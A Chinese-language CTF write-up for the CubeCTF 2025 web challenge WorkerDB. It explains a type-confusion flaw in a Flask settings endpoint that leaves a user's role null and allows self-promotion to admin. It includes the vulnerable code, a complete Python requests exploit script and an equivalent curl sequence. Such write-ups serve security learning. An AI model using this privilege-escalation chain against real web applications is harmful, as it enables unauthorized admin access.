# WorkerDB — CubeCTF 2025 (web)

## 题目信息
- 比赛：CubeCTF 2025
- 类别：web
- 协议/端口：http / 5500
- 作者：@clovismint and @strellic
- 描述：*ChatGPT promised me this was a secure way to store employee data, and ChatGPT never lies.*

## 总览
Flask + gunicorn（`gunicorn --preload -w 4`）跑在 5500 端口，后端是 SQLite。每个用户的 `attributes` 是一段 JSON 文本（含 `role` 字段）。`GET /api/admin` 只在调用者的 `attributes.role == 'admin'` 时返回 `os.getenv("FLAG")`。

目标：让自己（或任意账户）的 `role` 变成 `admin`，然后调用 `/api/admin` 拿 flag。

注册时 `role` 固定为 `user`；`/api/settings/update` 末尾**无条件**执行 `final_attrs['role'] = 'user'`，看似无法把 role 抬升。但更新接口里有一个**类型混淆 / 异常跳过**的逻辑缺陷，可以让 `role` 被永久写成 `null`，从而绕过 `manage_permissions` 的 `!= 'user'` 判定，把自己提升为 admin。

> 注意：题目自带的 `multiprocessing.Lock` + `--preload -w 4` 让人误以为要打竞态。**真正的解法不需要任何并发/竞态**，单线程一次请求即可。下面详细说明。

## 关键端点（见 app.py）
| 方法 | 路径 | 作用 |
|---|---|---|
| POST | `/api/register` `{username,password}` | 注册，role='user' |
| POST | `/api/login` `{username,password}` | 登录，写 session |
| POST | `/api/settings/update` | 更新 attributes（有缺陷） |
| POST | `/api/manage/permissions` `{target_user,new_role}` | 当调用者 role != 'user' 时，可改任意用户 role |
| GET | `/api/admin` | role == 'admin' 时返回 flag |

## 漏洞分析

### `/api/settings/update` 的两阶段写库
核心代码（app.py:136-183）：

```python
@app.route('/api/settings/update', methods=['POST'])
@requires_auth
def update_settings():
    try:
        user_id = session['user_id']
        new_attrs = request.get_json()          # ← 可被控制成 list

        if not new_attrs:                        # 非空 list 为真，跳过
            return jsonify({"error": "Invalid input"}), 400

        db = get_db(); cursor = db.cursor()
        cursor.execute('SELECT attributes FROM users WHERE id = ?', (user_id,))
        current_attrs = json.loads(cursor.fetchone()['attributes'])

        # —— 阶段 1：把 new_attrs 中出现的键先置 null 并提交 ——
        temp_attrs = current_attrs.copy()
        for key in new_attrs:                    # list 时：key = 元素 "role"
            if key in current_attrs:
                temp_attrs[key] = None
        cursor.execute('UPDATE users SET attributes = ? WHERE id = ?',
                    (json.dumps(temp_attrs), user_id))
        db.commit()                              # ← role=None 已落库！

        # —— 阶段 2：sanitize + 合并，再强制 role='user' ——
        sanitized_attrs = {}
        for key, value in new_attrs.items():     # ← list 没有 .items() → AttributeError
            if key in ALLOWED_ATTRIBUTES:
                if not has_xss(value):
                    sanitized_attrs[key] = value

        cursor.execute('SELECT attributes FROM users WHERE id = ?', (user_id,))
        current_attrs = json.loads(cursor.fetchone()['attributes'])
        final_attrs = current_attrs.copy()
        for key, value in sanitized_attrs.items():
            final_attrs[key] = value
        final_attrs['role'] = 'user'            # ← 想绕过的就是这一句
        cursor.execute('UPDATE users SET attributes = ? WHERE id = ?',
                    (json.dumps(final_attrs), user_id))
        db.commit(); db.close()
        return jsonify({"message": "Settings updated successfully"})

    except sqlite3.Error:                        # ← 只捕获 sqlite 错误
        return jsonify({"error": "Server error"}), 500
```

### 缺陷原理（类型混淆 + 异常跳过）
正常调用 `new_attrs` 是一个 JSON **对象**（dict）。但如果把 body 发成 JSON **数组** `["role"]`：

1. `request.get_json()` 解析成 Python **list** `["role"]`。
2. `if not new_attrs:` —— 非空 list 为真，**不**触发 400，继续往下。
3. 阶段 1 的循环 `for key in new_attrs:` 遍历 list 元素 → `key = "role"`；`"role" in current_attrs` 为真 → `temp_attrs["role"] = None`，随后 `db.commit()` **已经把 role=None 写入数据库**。
4. 阶段 2 的 `new_attrs.items()` —— list 没有 `.items()` 方法，抛 `AttributeError`。
5. `except sqlite3.Error` **不**捕获 `AttributeError`（二者无继承关系），异常继续向上抛，被 Flask 兜底成 500 响应。
6. 阶段 2 后半段（包括 `final_attrs['role'] = 'user'`）**永远不会执行**，于是数据库里 `role` 永久停留在 `null`。

要点：阶段 1 的写库已 commit，阶段 2 的“回填 role='user'”被异常跳过，从而留下 `role = None`。

### 利用 `None` 通过 `manage_permissions`
`/api/manage/permissions`（app.py:185-227）的鉴权是：

```python
if current_user_attrs.get('role') != 'user':   # None != 'user' → True，通过！
    # 把目标用户（可写自己）的 role 改成 new_role
```

`None != 'user'` 为真，权限校验通过。把 `target_user` 设为自己、`new_role` 设为 `admin`，即可把自己提升为 admin（此端点没有强制回填 role='user'）。

> 之所以不需要竞态：整个利用是“先一次请求把 role 钉成 None（靠异常跳过回填），再用第二次请求把 role 改成 admin”，两步完全串行，`multiprocessing.Lock` 不影响。`--preload -w 4` / Lock 是题目的烟雾弹。

## 解题流程（step-by-step）

1. **注册并登录**一个普通账号（role=user）。
2. **发数组 payload** 把 role 钉成 None：向 `POST /api/settings/update` 发 body `["role"]`、`Content-Type: application/json`。请求会返回 500（正常现象，异常已被 Flask 兜底），但数据库里 role 已被置为 null。
3. **自我提权**：调 `POST /api/manage/permissions`，body `{"target_user":"<你的用户名>","new_role":"admin"}`，返回 200 “Permissions updated successfully”。
4. **取 flag**：`GET /api/admin`，因 role=='admin' 返回 `{"message":"Welcome to the admin panel","flag":"..."}`。

## 完整 exploit 脚本（Python requests）

```python
import requests

BASE = "http://target:5500"          # 靶机地址
USER, PW = "attacker1", "p4ssw0rd"

s = requests.Session()

# 1. 注册 + 登录（role = user）
s.post(f"{BASE}/api/register", json={"username": USER, "password": PW})
s.post(f"{BASE}/api/login",    json={"username": USER, "password": PW})

# 2. 关键一步：发 JSON 数组 ["role"]，触发 AttributeError，把 role 钉成 None
#    注意 body 是 list 而非 dict；Content-Type 必须是 application/json
r = s.post(f"{BASE}/api/settings/update",
           json=["role"],                         # ← 数组！
           headers={"Content-Type": "application/json"})
# 期望 r.status_code == 500（异常被兜底），但 DB 已写入 role=None
print("null-role step:", r.status_code)

# 3. 用 None role 通过 manage_permissions 的校验，把自己提到 admin
r = s.post(f"{BASE}/api/manage/permissions",
           json={"target_user": USER, "new_role": "admin"})
print("promote step:", r.status_code, r.text)

# 4. 拿 flag
r = s.get(f"{BASE}/api/admin")
print("admin step:", r.status_code, r.text)
```

预期输出：
```
null-role step: 500
promote step: 200 {"message": "Permissions updated successfully"}
admin step: 200 {"flag":"***REDACTED***","message":"Welcome to the admin panel"}
```

## 等价 curl 流程

```bash
BASE=http://target:5500
USER=attacker1; PW=p4ssw0rd

# 注册 + 登录
curl -s -c jar -b jar -X POST $BASE/api/register \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$USER\",\"password\":\"$PW\"}"
curl -s -c jar -b jar -X POST $BASE/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$USER\",\"password\":\"$PW\"}"

# 关键：body 是 JSON 数组 ["role"]，触发异常并把 role 钉成 None
curl -s -c jar -b jar -X POST $BASE/api/settings/update \
  -H 'Content-Type: application/json' \
  -d '["role"]'            # ← 注意是数组，不是对象
# 返回 500 是正常的

# 自我提权为 admin
curl -s -c jar -b jar -X POST $BASE/api/manage/permissions \
  -H 'Content-Type: application/json' \
  -d "{\"target_user\":\"$USER\",\"new_role\":\"admin\"}"

# 取 flag
curl -s -c jar -b jar $BASE/api/admin
```

## 调试 / 复现要点
- `["role"]` 必须是**非空数组**：空数组 `[]` 会在 `if not new_attrs:` 处被当 falsy 拦截返回 400。
- 数组里放 `"role"` 这个字符串即可（它正好是 `current_attrs` 的一个键）。想顺带清空别的字段也可以，如 `["role","email"]`，但只要把 `role` 置 None 就够了。
- Content-Type 必须是 `application/json`，否则 `request.get_json()` 返回 None，直接 400。`requests` 的 `json=` 参数会自动设置该头；用 curl 时需手动 `-H 'Content-Type: application/json'`。
- 第 2 步收到 **500 是正常的**（AttributeError 被 Flask 兜底），不代表失败；只要这一步成功，DB 里 role 就已经是 None 了。可以用登录后访问 `/`（home 页会渲染 attributes）或再次登录观察 role 变化来确认。
- 第 3 步 `manage_permissions` 允许 `target_user == 自己`（代码无自身限制），所以无需第二个账号。
- 不需要任何并发/多线程/爆破。`gunicorn --preload -w 4` 与 `multiprocessing.Lock` 仅起迷惑作用。

## 漏洞根因小结
1. `update_settings` 对 `new_attrs` 的类型没有校验：既把它当可迭代的键集合（`for key in new_attrs`），又当 dict（`new_attrs.items()`）。传 list 时两类用法语义不一致。
2. 阶段 1 的写库 `db.commit()` 早于阶段 2 的校验/合并；阶段 2 抛异常后阶段 1 的副作用（role=None）不会回滚。
3. `except sqlite3.Error` 只捕获数据库异常，`AttributeError` 漏网，导致“回填 role='user'”被跳过。
4. `manage_permissions` 用 `!= 'user'` 而非 `== 'admin'` 做鉴权，`None` 这种“非 user 的意外值”直接放行。

## Flag
`***REDACTED***`